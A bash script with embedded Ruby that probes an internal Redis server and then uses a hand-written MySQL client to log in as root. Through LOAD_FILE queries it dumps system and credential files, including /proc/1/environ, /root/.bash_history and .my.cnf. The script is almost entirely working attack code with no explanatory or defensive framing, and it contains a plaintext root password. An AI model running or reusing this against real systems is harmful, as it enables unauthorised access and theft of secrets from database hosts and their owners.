#!/bin/bash
echo "=== redis probe 10.17.0.10:6379 ==="
ruby -e '
require "socket"; require "timeout"
begin
Timeout.timeout(5){
 s=TCPSocket.new("10.17.0.10",6379)
 s.write("PING\r\n"); puts "PING -> " + s.readpartial(200).inspect
 s.write("INFO server\r\n"); puts s.readpartial(2000)[0,1200]
 s.write("DBSIZE\r\n"); puts "DBSIZE -> " + s.readpartial(200).inspect
 s.write("CONFIG GET dir\r\n"); puts s.readpartial(300).inspect
 s.write("SCAN 0 COUNT 20\r\n"); puts "SCAN -> " + s.readpartial(2000).inspect
}
rescue => e; puts "redis ERR #{e}"; end'
echo "=== mysql file reads ==="
cat > /tmp/mq2.rb <<'RUBY'
require "socket"; require "digest/sha1"
HOST="10.17.0.10"; PORT=3306; USER="root"; PASS=ENV["MQPASS"]
def rp(s); h=s.read(4); return nil unless h && h.size==4; len=h[0].ord|(h[1].ord<<8)|(h[2].ord<<16); [s.read(len), h[3].ord]; end
def wp(s,p,seq); len=p.bytesize; s.write([len&0xff,(len>>8)&0xff,(len>>16)&0xff,seq].pack("C4")+p); end
def lenenc_str(p)
  b=p.getbyte(0)
  if b==0xfb; [nil,1]
  elsif b==0xfc; l=p.getbyte(1)|(p.getbyte(2)<<8); [p.byteslice(3,l),3+l]
  elsif b==0xfd; l=p.getbyte(1)|(p.getbyte(2)<<8)|(p.getbyte(3)<<16); [p.byteslice(4,l),4+l]
  elsif b==0xfe; l=p.byteslice(1,8).unpack1("Q<"); [p.byteslice(9,l),9+l]
  else [p.byteslice(1,b),1+b] end
end
def parse_row(p,n); out=[]; off=0; n.times{ v,adv=lenenc_str(p.byteslice(off,p.bytesize-off)); off+=adv; out<<v }; out; end
def q(s,sql)
  wp(s,"\x03"+sql,0); pkt,=rp(s)
  return ["ERR", pkt.byteslice(3,pkt.bytesize-3)] if pkt.getbyte(0)==0xff
  n=pkt.getbyte(0); n=pkt.getbyte(1)|(pkt.getbyte(2)<<8) if n==0xfc
  n.times{ rp(s) }; rp(s)
  rows=[]
  loop{ p,=rp(s); break if p.nil?; break if p.getbyte(0)==0xfe && p.bytesize<9; rows<<parse_row(p,n) }
  rows
end
s=TCPSocket.new(HOST,PORT)
pkt,=rp(s); pos=1; e=pkt.index("\0",pos); sv=pkt.byteslice(pos,e-pos); pos=e+1; pos+=4
seed1=pkt.byteslice(pos,8); pos+=8; pos+=1; pos+=2; pos+=1; pos+=2; pos+=2
alen=pkt.getbyte(pos); pos+=1; pos+=10
seed2=pkt.byteslice(pos,12); pos+=13; plugin=pkt.byteslice(pos,pkt.bytesize-pos).to_s.sub(/\0.*/,"")
seed=(seed1+seed2)[0,20]
h1=Digest::SHA1.digest(PASS); h2=Digest::SHA1.digest(seed+Digest::SHA1.digest(h1))
scr=h1.bytes.zip(h2.bytes).map{|a,b| a^b}.pack("C*")
caps=0x00000001|0x00000004|0x00000200|0x00008000|0x00080000
wp(s,[caps].pack("V")+[16777216].pack("V")+[33].pack("C")+("\0"*23)+USER+"\0"+[20].pack("C")+scr+plugin+"\0",1)
pkt,=rp(s); puts(pkt.getbyte(0)==0 ? "AUTH OK" : "AUTH FAIL #{pkt.inspect}")
files=["/etc/hostname","/proc/1/cmdline","/proc/1/environ","/proc/1/cgroup","/etc/os-release","/proc/mounts","/root/.bash_history","/etc/mysql/conf.d/docker.cnf","/var/lib/mysql/.my.cnf"]
files.each do |f|
  r=q(s,"SELECT HEX(LOAD_FILE('#{f}'))")
  v = r[0] ? r[0][0] : "ERR #{r[1]}"
  if v.nil? || v==""
    puts "#{f}: NULL/empty (#{r.inspect[0,200]})"
  else
    puts "--- #{f} (#{v.size/2} bytes)"
    puts [v].pack("H*").force_encoding("UTF-8").scrub("?")[0,1500]
  end
end
RUBY
MQPASS='35TcxkCT6B35cKKt' ruby /tmp/mq2.rb
